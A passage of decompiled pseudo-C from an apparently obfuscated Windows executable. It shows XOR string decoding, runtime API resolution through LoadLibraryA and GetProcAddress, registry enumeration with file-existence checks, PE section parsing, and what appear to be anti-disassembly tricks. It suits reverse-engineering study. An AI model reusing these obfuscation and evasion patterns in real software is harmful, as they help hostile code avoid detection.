              piVar6 = (int *)((int)piVar6 + 1);
              piVar7 = (int *)((int)piVar7 + 1);
            }
            FUN_00411e70(local_4,(int)local_8,pbVar2);
            uVar4 = param_2;
            goto LAB_00419255;
          }
LAB_00419259:
          piVar1 = HeapAlloc(DAT_0042fe8c,0,uVar4);
          if (piVar1 != (int *)0x0) {
            uVar5 = (uint)*pbVar2 << 4;
            if (uVar4 <= (uint)*pbVar2 << 4) {
              uVar5 = uVar4;
            }
            piVar6 = param_1;
            piVar7 = piVar1;
            for (uVar4 = uVar5 >> 2; uVar4 != 0; uVar4 = uVar4 - 1) {
              *piVar7 = *piVar6;
              piVar6 = piVar6 + 1;
              piVar7 = piVar7 + 1;
            }
            for (uVar5 = uVar5 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
              *(char *)piVar7 = (char)*piVar6;
              piVar6 = (int *)((int)piVar6 + 1);
              piVar7 = (int *)((int)piVar7 + 1);
            }
            FUN_00411e70(local_4,(int)local_8,pbVar2);
            uVar4 = param_2;
          }
        }
        else {
LAB_00419255:
          if (piVar1 == (int *)0x0) goto LAB_00419259;
        }
        FUN_00411a70(9);
      }
    }
    if ((piVar1 != (int *)0x0) || (DAT_0042d6fc == 0)) {
      return piVar1;
    }
    iVar3 = FUN_00412360(uVar4);
    if (iVar3 == 0) {
      return (int *)0x0;
    }
  } while( true );
}



byte * __cdecl FUN_00419300(byte *param_1,uint param_2)

{
  byte bVar1;
  uint uVar2;
  byte *pbVar3;
  
  if (DAT_0042da30 == 0) {
    pbVar3 = (byte *)_strchr((char *)param_1,param_2);
    return pbVar3;
  }
  FUN_004119f0(0x19);
  bVar1 = *param_1;
  while (uVar2 = (uint)bVar1, bVar1 != 0) {
    if ((*(byte *)((int)&DAT_0042d828 + uVar2 + 1) & 4) == 0) {
      pbVar3 = param_1;
      if (param_2 == uVar2) break;
    }
    else {
      pbVar3 = param_1 + 1;
      if (param_1[1] == 0) {
        FUN_00411a70(0x19);
        return (byte *)0x0;
      }
      if (param_2 == CONCAT11(bVar1,param_1[1])) {
        FUN_00411a70(0x19);
        return param_1;
      }
    }
    param_1 = pbVar3 + 1;
    bVar1 = pbVar3[1];
  }
  FUN_00411a70(0x19);
  return (byte *)((param_2 != uVar2) - 1 & (uint)param_1);
}



char * __cdecl FUN_004193d0(char *param_1)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  uint uVar4;
  char *pcVar5;
  char *pcVar6;
  
  if (param_1 != (char *)0x0) {
    uVar3 = 0xffffffff;
    pcVar2 = param_1;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar2;
      pcVar2 = pcVar2 + 1;
    } while (cVar1 != '\0');
    pcVar2 = (char *)FUN_0040f650(~uVar3);
    if (pcVar2 != (char *)0x0) {
      uVar3 = 0xffffffff;
      do {
        pcVar5 = param_1;
        if (uVar3 == 0) break;
        uVar3 = uVar3 - 1;
        pcVar5 = param_1 + 1;
        cVar1 = *param_1;
        param_1 = pcVar5;
      } while (cVar1 != '\0');
      uVar3 = ~uVar3;
      pcVar5 = pcVar5 + -uVar3;
      pcVar6 = pcVar2;
      for (uVar4 = uVar3 >> 2; uVar4 != 0; uVar4 = uVar4 - 1) {
        *(undefined4 *)pcVar6 = *(undefined4 *)pcVar5;
        pcVar5 = pcVar5 + 4;
        pcVar6 = pcVar6 + 4;
      }
      for (uVar3 = uVar3 & 3; uVar3 != 0; uVar3 = uVar3 - 1) {
        *pcVar6 = *pcVar5;
        pcVar5 = pcVar5 + 1;
        pcVar6 = pcVar6 + 1;
      }
      return pcVar2;
    }
  }
  return (char *)0x0;
}



void RtlUnwind(PVOID TargetFrame,PVOID TargetIp,PEXCEPTION_RECORD ExceptionRecord,PVOID ReturnValue)

{
                    // WARNING: Could not recover jumptable at 0x00419420. Too many branches
                    // WARNING: Treating indirect jump as call
  RtlUnwind(TargetFrame,TargetIp,ExceptionRecord,ReturnValue);
  return;
}



// WARNING: Instruction at (ram,0x0041a119) overlaps instruction at (ram,0x0041a118)
// 
// WARNING: Removing unreachable block (ram,0x0041a106)
// WARNING: Removing unreachable block (ram,0x0041a112)
// WARNING: Removing unreachable block (ram,0x0041a10d)
// WARNING: Removing unreachable block (ram,0x0041a0a4)
// WARNING: Removing unreachable block (ram,0x0041a068)
// WARNING: Removing unreachable block (ram,0x0041a05a)
// WARNING: Removing unreachable block (ram,0x0041a11b)
// WARNING: Removing unreachable block (ram,0x0041a118)
// WARNING: Heritage AFTER dead removal. Example location: s0xfffffff4 : 0x0041a124
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined2 FUN_0041a000(void)

{
  code *pcVar1;
  LPCSTR lpSubKey;
  undefined1 *puVar2;
  bool bVar3;
  undefined4 local_c;
  HKEY local_8;
  
  local_c = 0;
  lpSubKey = FUN_0041b3c0(&DAT_00428180);
  bVar3 = false;
  if (lpSubKey != (LPCSTR)0x0) {
    puVar2 = (undefined1 *)RegOpenKeyA((HKEY)0x80000002,lpSubKey,&local_8);
    if (bVar3) goto LAB_0041a05f_1;
    bVar3 = false;
    while (!bVar3) {
LAB_0041a05f_1:
      bVar3 = true;
    }
    if (!bVar3) {
      puVar2 = &DAT_90870972;
    }
    if (puVar2 == (undefined1 *)0x0) {
      FUN_0041a130(local_8,(undefined2 *)&local_c);
      if ((undefined1 *)0xfffffff7 < &stack0xffffffe8) goto LAB_0041a09b_1;
      bVar3 = false;
      while (!bVar3) {
LAB_0041a09b_1:
        bVar3 = true;
      }
      RegCloseKey(local_8);
      if (!bVar3) {
        bVar3 = true;
      }
      if (!bVar3) {
        pcVar1 = (code *)swi(0x20);
        (*pcVar1)();
      }
    }
    FUN_0040f5e0(lpSubKey);
  }
  return (undefined2)local_c;
}



// WARNING: Instruction at (ram,0x0041a260) overlaps instruction at (ram,0x0041a25f)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041a201)
// WARNING: Removing unreachable block (ram,0x0041a262)
// WARNING: Removing unreachable block (ram,0x0041a178)
// WARNING: Removing unreachable block (ram,0x0041a186)
// WARNING: Removing unreachable block (ram,0x0041a18e)
// WARNING: Removing unreachable block (ram,0x0041a15b)
// WARNING: Removing unreachable block (ram,0x0041a281)
// WARNING: Removing unreachable block (ram,0x0041a28f)
// WARNING: Removing unreachable block (ram,0x0041a254)

uint * __cdecl FUN_0041a130(HKEY param_1,undefined2 *param_2)

{
  code *pcVar1;
  HKEY hKey;
  uint *puVar2;
  LSTATUS LVar3;
  undefined4 uVar4;
  DWORD dwIndex;
  bool bVar5;
  HKEY__ local_314 [128];
  byte local_114 [260];
  _FILETIME local_10;
  DWORD local_8;
  
  hKey = param_1;
  bVar5 = false;
  dwIndex = 0;
  while( true ) {
    param_1 = (HKEY)0x200;
    puVar2 = (uint *)RegEnumKeyExA(hKey,dwIndex,(LPSTR)local_314,(LPDWORD)&param_1,(LPDWORD)0x0,
                                   (LPSTR)0x0,(LPDWORD)0x0,&local_10);
    if (bVar5) goto LAB_0041a17d_1;
    bVar5 = false;
    while (!bVar5) {
LAB_0041a17d_1:
      bVar5 = true;
    }
    if (!bVar5) {
      bVar5 = true;
    }
    if (!bVar5) {
      pcVar1 = (code *)swi(0x20);
      (*pcVar1)();
    }
    if (puVar2 != (uint *)0x0) break;
    local_8 = 0x104;
    LVar3 = FUN_0041a3c0(hKey,local_314,local_114,&local_8);
    if (LVar3 == 0) {
      local_114[local_8] = 0;
      uVar4 = FUN_0041a2e0(local_114);
      bVar5 = false;
      if ((short)uVar4 != 0) {
        while (!bVar5) {
          bVar5 = true;
        }
        *param_2 = 1;
        if (!bVar5) {
          bVar5 = true;
        }
        if (!bVar5) {
          pcVar1 = (code *)swi(0x20);
          (*pcVar1)();
        }
        return (uint *)0x0;
      }
    }
    dwIndex = dwIndex + 1;
    bVar5 = false;
    while (!bVar5) {
      bVar5 = true;
    }
  }
  return puVar2;
}



// WARNING: Instruction at (ram,0x0041a369) overlaps instruction at (ram,0x0041a368)
// 
// WARNING: Removing unreachable block (ram,0x0041a320)
// WARNING: Removing unreachable block (ram,0x0041a313)
// WARNING: Removing unreachable block (ram,0x0041a35d)
// WARNING: Removing unreachable block (ram,0x0041a32e)
// WARNING: Removing unreachable block (ram,0x0041a36b)

undefined4 __cdecl FUN_0041a2e0(byte *param_1)

{
  code *pcVar1;
  char *pcVar2;
  byte *pbVar3;
  uint uVar4;
  undefined2 uVar5;
  undefined2 extraout_var;
  undefined2 uVar6;
  bool bVar7;
  
  pcVar2 = _strrchr((char *)param_1,0x5c);
  bVar7 = false;
  if (pcVar2 == (char *)0x0) {
    while (!bVar7) {
      bVar7 = true;
    }
    pbVar3 = param_1;
    if (!bVar7) {
      pbVar3 = &DAT_90870972;
    }
  }
  else {
    pbVar3 = (byte *)(pcVar2 + 1);
  }
  uVar6 = 0;
  uVar4 = FUN_0041b3fc(&DAT_004281b8,pbVar3);
  bVar7 = false;
  if (uVar4 == 0) {
    while (!bVar7) {
      bVar7 = true;
    }
    uVar4 = GetFileAttributesA((LPCSTR)param_1);
    bVar7 = uVar4 != 0xffffffff;
    if (uVar4 != 0xffffffff) {
      uVar6 = 1;
    }
  }
  uVar5 = (undefined2)(uVar4 >> 0x10);
  if (!bVar7) {
    bVar7 = true;
  }
  if (!bVar7) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
    uVar5 = extraout_var;
  }
  return CONCAT22(uVar5,uVar6);
}



// WARNING: Instruction at (ram,0x0041a49f) overlaps instruction at (ram,0x0041a49e)
// 
// WARNING: Removing unreachable block (ram,0x0041a443)
// WARNING: Removing unreachable block (ram,0x0041a4a1)
// WARNING: Heritage AFTER dead removal. Example location: s0x00000008 : 0x0041a4aa
// WARNING: Restarted to delay deadcode elimination for space: stack

LSTATUS __cdecl FUN_0041a3c0(HKEY param_1,HKEY param_2,LPBYTE param_3,LPDWORD param_4)

{
  code *pcVar1;
  byte *pbVar2;
  byte *pbVar3;
  LPCSTR lpValueName;
  undefined1 in_CF;
  undefined1 uVar4;
  bool bVar5;
  
  pbVar2 = (byte *)RegOpenKeyExA(param_1,(LPCSTR)param_2,0,0x20019,&param_2);
  if (!(bool)in_CF) {
    in_CF = true;
  }
  pbVar3 = pbVar2;
  if (!(bool)in_CF) {
    pcVar1 = (code *)swi(0x20);
    pbVar3 = (byte *)(*pcVar1)();
  }
  uVar4 = false;
  if (pbVar2 == (byte *)0x0) {
    while (bVar5 = false, (bool)uVar4) {
      uVar4 = (char)*pbVar3 < '\0';
      *pbVar3 = *pbVar3 << 1 | uVar4;
    }
    while (!bVar5) {
      bVar5 = true;
    }
    lpValueName = FUN_0041b3c0(&DAT_004281a8);
    uVar4 = false;
    if (lpValueName != (LPCSTR)0x0) {
      pbVar2 = (byte *)RegQueryValueExA(param_2,lpValueName,(LPDWORD)0x0,(LPDWORD)&param_1,param_3,
                                        param_4);
      FUN_0040f5e0(lpValueName);
      if ((undefined1 *)0xfffffffb < &stack0xfffffff0) goto LAB_0041a498_1;
      uVar4 = false;
      while (!(bool)uVar4) {
LAB_0041a498_1:
        uVar4 = true;
      }
    }
    RegCloseKey(param_2);
  }
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  return (LSTATUS)pbVar2;
}



undefined4 __cdecl FUN_0041a500(undefined4 *param_1)

{
  undefined4 local_138 [16];
  int local_f8 [13];
  undefined4 local_c4;
  
  FUN_0041ac90(param_1,local_138,local_f8);
  return local_c4;
}



DWORD __cdecl
FUN_0041a530(undefined4 *param_1,undefined4 param_2,DWORD param_3,undefined4 *param_4,uint *param_5,
            uint *param_6,uint *param_7)

{
  DWORD DVar1;
  uint uVar2;
  uint uVar3;
  undefined4 local_160 [2];
  uint local_158;
  uint local_154;
  uint local_150;
  undefined4 local_14c;
  int local_138;
  uint local_132;
  uint local_124;
  uint local_c0;
  uint local_b8;
  uint local_b0;
  uint local_ac;
  uint local_98;
  uint local_94;
  uint local_78;
  uint local_60;
  undefined4 local_40 [15];
  int local_4;
  
  FUN_0041ac90(param_1,local_40,&local_138);
  DVar1 = (local_124 & 0xffff) + 0x18 + local_4;
  uVar2 = DVar1 + (local_132 & 0xffff) * 0x28;
  if (param_3 != 0) {
    DVar1 = param_3;
  }
  *param_4 = 0;
  *param_5 = 0;
  *param_6 = 0;
  switch(param_2) {
  case 1:
    DVar1 = FUN_0041ad40(param_1,0x20000020,0x20000020,DVar1,uVar2,local_160);
LAB_0041a72e:
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      uVar2 = FUN_0041aee0((int)local_160);
      *param_5 = uVar2;
      return DVar1;
    }
    break;
  case 2:
    while (DVar1 = FUN_0041ad40(param_1,0xc0000040,0xc0000040,DVar1,uVar2,local_160), DVar1 != 0) {
      uVar3 = FUN_0041ab00(local_154,param_1);
      if ((char)uVar3 == '\0') {
        if (DVar1 == 0) {
          return 0;
        }
        *param_4 = local_14c;
        *param_6 = local_154;
        uVar2 = FUN_0041aee0((int)local_160);
        *param_5 = uVar2;
        return DVar1;
      }
      DVar1 = DVar1 + 0x28;
    }
    break;
  case 3:
    DVar1 = FUN_0041ada0(param_1,&DAT_0042943c,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      uVar2 = FUN_0041aee0((int)local_160);
      *param_5 = uVar2;
      return DVar1;
    }
    break;
  default:
    *param_4 = 0;
    *param_5 = 0;
    *param_6 = 0;
    break;
  case 5:
    DVar1 = FUN_0041ace0(param_1,local_b0,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      *param_5 = local_ac;
      return DVar1;
    }
    break;
  case 6:
    DVar1 = FUN_0041ace0(param_1,local_b8,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      *param_5 = local_158;
      if (local_158 == 0) {
        *param_5 = local_150;
      }
      *param_7 = local_b8;
      return DVar1;
    }
    break;
  case 7:
    DVar1 = FUN_0041ace0(param_1,local_c0,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      uVar2 = FUN_0041aee0((int)local_160);
      *param_5 = uVar2;
      *param_7 = local_c0;
      return DVar1;
    }
    break;
  case 8:
    DVar1 = FUN_0041ace0(param_1,local_98,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      *param_5 = local_94;
      return DVar1;
    }
    if (local_98 != 0) {
      *param_4 = 0;
      *param_6 = local_98;
      *param_5 = local_94;
      return 0;
    }
    break;
  case 9:
    DVar1 = FUN_0041ace0(param_1,local_78,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      uVar2 = FUN_0041aee0((int)local_160);
      *param_5 = uVar2;
      *param_7 = local_78;
      return DVar1;
    }
    break;
  case 10:
    while( true ) {
      DVar1 = FUN_0041ad40(param_1,0x40000040,0xc0000060,DVar1,uVar2,local_160);
      if (DVar1 == 0) break;
      uVar3 = FUN_0041ab00(local_154,param_1);
      if ((char)uVar3 == '\0') goto LAB_0041a72e;
      DVar1 = DVar1 + 0x28;
    }
    break;
  case 0xb:
    DVar1 = FUN_0041ace0(param_1,local_60,DVar1,uVar2,local_160);
    if (DVar1 != 0) {
      *param_4 = local_14c;
      *param_6 = local_154;
      uVar2 = FUN_0041aee0((int)local_160);
      *param_5 = uVar2;
      *param_7 = local_60;
      return DVar1;
    }
  }
  return 0;
}



DWORD __cdecl
FUN_0041aa00(undefined4 *param_1,uint param_2,undefined4 *param_3,uint *param_4,undefined4 *param_5)

{
  DWORD DVar1;
  uint uVar2;
  undefined4 local_160 [3];
  undefined4 local_154;
  undefined4 local_14c;
  undefined4 local_138 [15];
  int local_fc;
  int local_f8;
  uint local_f2;
  uint local_e4;
  
  FUN_0041ac90(param_1,local_138,&local_f8);
  DVar1 = local_fc + 0x18 + (local_e4 & 0xffff);
  *param_3 = 0;
  *param_4 = 0;
  *param_5 = 0;
  DVar1 = FUN_0041ace0(param_1,param_2,DVar1,DVar1 + (local_f2 & 0xffff) * 0x28,local_160);
  if (DVar1 != 0) {
    *param_3 = local_14c;
    *param_5 = local_154;
    uVar2 = FUN_0041aee0((int)local_160);
    *param_4 = uVar2;
  }
  return DVar1;
}



void __cdecl FUN_0041aac0(undefined4 *param_1,undefined4 *param_2)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 local_138 [16];
  int local_f8 [30];
  undefined4 local_80 [32];
  
  FUN_0041ac90(param_1,local_138,local_f8);
  puVar2 = local_80;
  for (iVar1 = 0x20; iVar1 != 0; iVar1 = iVar1 + -1) {
    *param_2 = *puVar2;
    puVar2 = puVar2 + 1;
    param_2 = param_2 + 1;
  }
  return;
}



uint __cdecl FUN_0041ab00(int param_1,undefined4 *param_2)

{
  uint uVar1;
  int *piVar2;
  int local_80 [32];
  
  FUN_0041aac0(param_2,local_80);
  piVar2 = local_80;
  uVar1 = 0;
  do {
    if (param_1 == *piVar2) {
      return CONCAT31((int3)(uVar1 >> 8),1);
    }
    uVar1 = uVar1 + 1;
    piVar2 = piVar2 + 2;
  } while (uVar1 < 0x10);
  return uVar1 & 0xffffff00;
}



void __cdecl
FUN_0041ab50(undefined4 *param_1,undefined4 param_2,DWORD param_3,undefined4 *param_4,uint *param_5,
            uint *param_6)

{
  FUN_0041a530(param_1,param_2,param_3,param_4,param_5,param_6,(uint *)&param_6);
  return;
}



void __cdecl
FUN_0041ab80(undefined4 *param_1,undefined4 param_2,undefined4 *param_3,uint *param_4,uint *param_5)

{
  FUN_0041ab50(param_1,param_2,0,param_3,param_4,param_5);
  return;
}



void __cdecl
FUN_0041abb0(undefined4 *param_1,undefined4 *param_2,uint *param_3,uint *param_4,uint *param_5)

{
  FUN_0041a530(param_1,6,0,param_2,param_3,param_4,param_5);
  return;
}



void __cdecl FUN_0041abe0(undefined4 *param_1,undefined4 *param_2,uint *param_3,uint *param_4)

{
  FUN_0041a530(param_1,0xb,0,param_2,param_3,param_4,(uint *)&param_4);
  return;
}



void __cdecl FUN_0041ac10(undefined4 *param_1,undefined4 *param_2,uint *param_3,uint *param_4)

{
  FUN_0041a530(param_1,7,0,param_2,param_3,param_4,(uint *)&param_4);
  return;
}



void __cdecl FUN_0041ac40(undefined4 *param_1,undefined4 *param_2,uint *param_3,uint *param_4)

{
  FUN_0041a530(param_1,9,0,param_2,param_3,param_4,(uint *)&param_4);
  return;
}



void __cdecl FUN_0041ac70(undefined4 *param_1,int *param_2)

{
  undefined4 local_40 [16];
  
  FUN_0041ac90(param_1,local_40,param_2);
  return;
}



bool __cdecl FUN_0041ac90(undefined4 *param_1,undefined4 *param_2,int *param_3)

{
  FUN_0040c180(param_1,0,0x40,param_2);
  FUN_0040c180(param_1,param_2[0xf],0xf8,param_3);
  return *param_3 == 0x4550;
}



DWORD __cdecl
FUN_0041ace0(undefined4 *param_1,uint param_2,DWORD param_3,uint param_4,undefined4 *param_5)

{
  int iVar1;
  
  if (param_4 <= param_3) {
    return 0;
  }
  while( true ) {
    FUN_0040c180(param_1,param_3,0x28,param_5);
    iVar1 = param_5[2];
    if (iVar1 == 0) {
      iVar1 = param_5[4];
    }
    if (((uint)param_5[3] <= param_2) && (param_2 < (uint)(iVar1 + param_5[3]))) break;
    param_3 = param_3 + 0x28;
    if (param_4 <= param_3) {
      return 0;
    }
  }
  return param_3;
}



DWORD __cdecl
FUN_0041ad40(undefined4 *param_1,uint param_2,uint param_3,DWORD param_4,uint param_5,
            undefined4 *param_6)

{
  if (param_5 <= param_4) {
    return 0;
  }
  do {
    FUN_0040c180(param_1,param_4,0x28,param_6);
    if ((param_3 & param_6[9]) == param_2) {
      return param_4;
    }
    param_4 = param_4 + 0x28;
  } while (param_4 < param_5);
  return 0;
}



DWORD __cdecl
FUN_0041ada0(undefined4 *param_1,byte *param_2,DWORD param_3,uint param_4,undefined4 *param_5)

{
  byte bVar1;
  byte *pbVar2;
  int iVar3;
  byte *pbVar4;
  bool bVar5;
  undefined4 local_c;
  undefined4 local_8;
  undefined1 local_4;
  
  if (param_4 <= param_3) {
    return 0;
  }
  do {
    FUN_0040c180(param_1,param_3,0x28,param_5);
    local_c = *param_5;
    local_8 = param_5[1];
    local_4 = 0;
    pbVar2 = (byte *)&local_c;
    pbVar4 = param_2;
    do {
      bVar1 = *pbVar2;
      bVar5 = bVar1 < *pbVar4;
      if (bVar1 != *pbVar4) {
LAB_0041ae15:
        iVar3 = (1 - (uint)bVar5) - (uint)(bVar5 != 0);
        goto LAB_0041ae1a;
      }
      if (bVar1 == 0) break;
      bVar1 = pbVar2[1];
      bVar5 = bVar1 < pbVar4[1];
      if (bVar1 != pbVar4[1]) goto LAB_0041ae15;
      pbVar2 = pbVar2 + 2;
      pbVar4 = pbVar4 + 2;
    } while (bVar1 != 0);
    iVar3 = 0;
LAB_0041ae1a:
    if (iVar3 == 0) {
      return param_3;
    }
    param_3 = param_3 + 0x28;
    if (param_4 <= param_3) {
      return 0;
    }
  } while( true );
}



bool __cdecl FUN_0041ae50(undefined4 *param_1,DWORD param_2,byte *param_3)

{
  byte bVar1;
  byte *pbVar2;
  bool bVar3;
  undefined4 local_34;
  undefined4 local_30;
  undefined1 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  
  FUN_0040c180(param_1,param_2,0x28,&local_28);
  local_34 = local_28;
  local_30 = local_24;
  local_2c = 0;
  pbVar2 = (byte *)&local_34;
  while( true ) {
    bVar1 = *param_3;
    bVar3 = bVar1 < *pbVar2;
    if (bVar1 != *pbVar2) break;
    if (bVar1 == 0) {
      return true;
    }
    bVar1 = param_3[1];
    bVar3 = bVar1 < pbVar2[1];
    if (bVar1 != pbVar2[1]) break;
    param_3 = param_3 + 2;
    pbVar2 = pbVar2 + 2;
    if (bVar1 == 0) {
      return true;
    }
  }
  return 1 - bVar3 == (uint)(bVar3 != 0);
}



uint __cdecl FUN_0041aee0(int param_1)

{
  uint uVar1;
  
  uVar1 = *(uint *)(param_1 + 8);
  if (uVar1 == 0) {
    uVar1 = *(uint *)(param_1 + 0x10);
  }
  else if (*(uint *)(param_1 + 0x10) <= uVar1) {
    return *(uint *)(param_1 + 0x10);
  }
  return uVar1;
}



// WARNING: Instruction at (ram,0x0041af61) overlaps instruction at (ram,0x0041af60)
// 
// WARNING: Removing unreachable block (ram,0x0041af63)

HMODULE __cdecl FUN_0041af00(char *param_1)

{
  code *pcVar1;
  LPCSTR lpLibFileName;
  bool bVar2;
  HMODULE local_8;
  
  local_8 = (HMODULE)0x0;
  if (param_1 != (char *)0x0) {
    lpLibFileName = FUN_0041b3c0(param_1);
    bVar2 = false;
    if (lpLibFileName != (LPCSTR)0x0) {
      local_8 = LoadLibraryA(lpLibFileName);
      if (!bVar2) {
        bVar2 = true;
      }
      if (!bVar2) {
        pcVar1 = (code *)swi(0x20);
        (*pcVar1)();
      }
      FUN_0040f5e0(lpLibFileName);
      if ((undefined1 *)0xfffffffb < &stack0xffffffe4) goto LAB_0041af5a_1;
      bVar2 = false;
      while (!bVar2) {
LAB_0041af5a_1:
        bVar2 = true;
      }
    }
  }
  return local_8;
}



// WARNING: Instruction at (ram,0x0041afcb) overlaps instruction at (ram,0x0041afca)
// 
// WARNING: Removing unreachable block (ram,0x0041afcd)

HMODULE __cdecl FUN_0041af8a(char *param_1)

{
  code *pcVar1;
  LPCSTR lpModuleName;
  bool bVar2;
  HMODULE local_8;
  
  local_8 = (HMODULE)0x0;
  bVar2 = false;
  if (param_1 != (char *)0x0) {
    lpModuleName = FUN_0041b3c0(param_1);
    bVar2 = false;
    if (lpModuleName != (LPCSTR)0x0) {
      local_8 = GetModuleHandleA(lpModuleName);
      if (bVar2) goto LAB_0041afc4_1;
      bVar2 = false;
      while (!bVar2) {
LAB_0041afc4_1:
        bVar2 = true;
      }
      FUN_0040f5e0(lpModuleName);
      bVar2 = (undefined1 *)0xfffffffb < &stack0xffffffe4;
    }
  }
  if (!bVar2) {
    bVar2 = true;
  }
  if (!bVar2) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  return local_8;
}



FARPROC __cdecl FUN_0041b014(HMODULE param_1,char *param_2)

{
  code *pcVar1;
  LPCSTR lpProcName;
  bool bVar2;
  undefined4 local_8;
  
  local_8 = (FARPROC)0x0;
  if (param_1 != (HMODULE)0x0) {
    lpProcName = FUN_0041b3c0(param_2);
    bVar2 = false;
    if (lpProcName != (LPCSTR)0x0) {
      local_8 = GetProcAddress(param_1,lpProcName);
      if (!bVar2) {
        bVar2 = true;
      }
      if (!bVar2) {
        pcVar1 = (code *)swi(0x20);
        (*pcVar1)();
      }
      FUN_0040f5e0(lpProcName);
    }
  }
  return local_8;
}



// WARNING: Instruction at (ram,0x0041b134) overlaps instruction at (ram,0x0041b133)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041b136)
// WARNING: Removing unreachable block (ram,0x0041b128)
// WARNING: Removing unreachable block (ram,0x0041b0f5)
// WARNING: Heritage AFTER dead removal. Example location: s0xfffffff8 : 0x0041b13f
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined4 __cdecl FUN_0041b0b6(char *param_1,char *param_2)

{
  bool bVar1;
  HMODULE local_c;
  undefined4 local_8;
  
  local_c = FUN_0041af8a(param_1);
  if (local_c == (HMODULE)0x0) {
    local_c = FUN_0041af00(param_1);
    if ((undefined1 *)0xfffffffb < &stack0xffffffe4) goto LAB_0041b0ec_1;
    bVar1 = false;
    while (!bVar1) {
LAB_0041b0ec_1:
      bVar1 = true;
    }
  }
  if (local_c != (HMODULE)0x0) {
    FUN_0041b014(local_c,param_2);
  }
  if (local_c != (HMODULE)0x0 && (undefined1 *)0xfffffff7 < &stack0xffffffe0) goto LAB_0041b12d_1;
  bVar1 = false;
  while (!bVar1) {
LAB_0041b12d_1:
    bVar1 = true;
  }
  return local_8;
}



bool FUN_0041b149(void)

{
  HMODULE pHVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool local_c;
  
  pHVar1 = FUN_0041af00(&DAT_004294a0);
  if (pHVar1 == (HMODULE)0x0) {
    local_c = false;
  }
  else {
    DAT_0042d3d4 = FUN_0041b014(pHVar1,&DAT_004294b0);
    bVar2 = DAT_0042d3d4 != (FARPROC)0x0;
    DAT_0042d3d8 = FUN_0041b014(pHVar1,&DAT_004294c8);
    bVar3 = DAT_0042d3d8 != (FARPROC)0x0;
    DAT_0042d3dc = FUN_0041b014(pHVar1,&DAT_004294e0);
    bVar4 = DAT_0042d3dc != (FARPROC)0x0;
    DAT_0042d3e0 = FUN_0041b014(pHVar1,&DAT_004294f0);
    bVar5 = DAT_0042d3e0 != (FARPROC)0x0;
    DAT_0042d3e4 = FUN_0041b014(pHVar1,&DAT_00429500);
    bVar6 = DAT_0042d3e4 != (FARPROC)0x0;
    DAT_0042d3e8 = FUN_0041b014(pHVar1,&DAT_00429510);
    bVar7 = DAT_0042d3e8 != (FARPROC)0x0;
    DAT_0042d3ec = FUN_0041b014(pHVar1,&DAT_00429520);
    bVar8 = DAT_0042d3ec != (FARPROC)0x0;
    DAT_0042d3f0 = FUN_0041b014(pHVar1,&DAT_00429530);
    bVar9 = DAT_0042d3f0 != (FARPROC)0x0;
    DAT_0042d3f4 = FUN_0041b014(pHVar1,&DAT_00429540);
    local_c = DAT_0042d3f4 != (FARPROC)0x0 &&
              (bVar9 && (bVar8 && (bVar7 && (bVar6 && (bVar5 && (bVar4 && (bVar3 && bVar2)))))));
  }
  return local_c;
}



bool FUN_0041b2cc(void)

{
  HMODULE pHVar1;
  bool local_c;
  
  pHVar1 = FUN_0041af00(&DAT_00429558);
  if (pHVar1 == (HMODULE)0x0) {
    local_c = false;
  }
  else {
    DAT_0042d3fc = FUN_0041b014(pHVar1,&DAT_00429568);
    local_c = DAT_0042d3fc != (FARPROC)0x0;
    DAT_0042d3f8 = FUN_0041b014(pHVar1,&DAT_00429580);
    local_c = DAT_0042d3f8 != (FARPROC)0x0 && local_c;
  }
  return local_c;
}



bool FUN_0041b348(void)

{
  bool bVar1;
  
  bVar1 = FUN_0041b149();
  return bVar1;
}



undefined1 * __cdecl FUN_0041b360(undefined1 *param_1,undefined1 *param_2)

{
  int iVar1;
  int local_8;
  
  local_8 = 0;
  *param_1 = *param_2;
  while (param_2[local_8] != '\0') {
    iVar1 = local_8 + 1;
    param_1[iVar1] = param_2[iVar1] - 1 ^ param_1[local_8];
    local_8 = iVar1;
  }
  param_1[local_8] = 0;
  return param_1;
}



undefined1 * __cdecl FUN_0041b3c0(char *param_1)

{
  size_t sVar1;
  undefined1 *puVar2;
  
  sVar1 = _strlen(param_1);
  puVar2 = (undefined1 *)FUN_0040f650(sVar1 + 1);
  if (puVar2 != (undefined1 *)0x0) {
    FUN_0041b360(puVar2,param_1);
  }
  return puVar2;
}



uint __cdecl FUN_0041b3fc(char *param_1,byte *param_2)

{
  byte *pbVar1;
  undefined4 local_c;
  
  pbVar1 = FUN_0041b3c0(param_1);
  if (pbVar1 == (byte *)0x0) {
    local_c = 2;
  }
  else {
    local_c = FUN_00418640(pbVar1,param_2);
    FUN_0040f5e0(pbVar1);
  }
  return local_c;
}



undefined1 * __cdecl FUN_0041b446(undefined1 *param_1,undefined1 *param_2)

{
  int iVar1;
  int local_8;
  
  local_8 = 0;
  *param_2 = *param_1;
  while (param_1[local_8] != '\0') {
    iVar1 = local_8 + 1;
